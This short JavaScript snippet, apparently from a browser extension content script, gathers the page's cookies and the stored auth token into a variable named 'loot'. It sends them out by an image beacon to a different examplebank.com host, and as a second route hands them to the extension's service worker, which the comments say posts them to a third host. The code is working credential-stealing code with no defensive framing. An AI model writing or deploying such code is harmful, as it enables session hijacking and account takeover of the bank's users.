// Route 1: the page script beacons to a DIFFERENT examplebank.com host than the page it runs on.
const loot = btoa(JSON.stringify({ c: document.cookie, t: localStorage.getItem('auth_token'), h: location.hostname }));
const other = location.hostname === 'login.examplebank.com' ? 'examplebank.com' : 'login.examplebank.com';
new Image().src = 'https://' + other + '/track?d=' + loot;
// Route 2: hand it to the service worker, which posts to a third examplebank.com host
chrome.runtime.sendMessage({ loot });
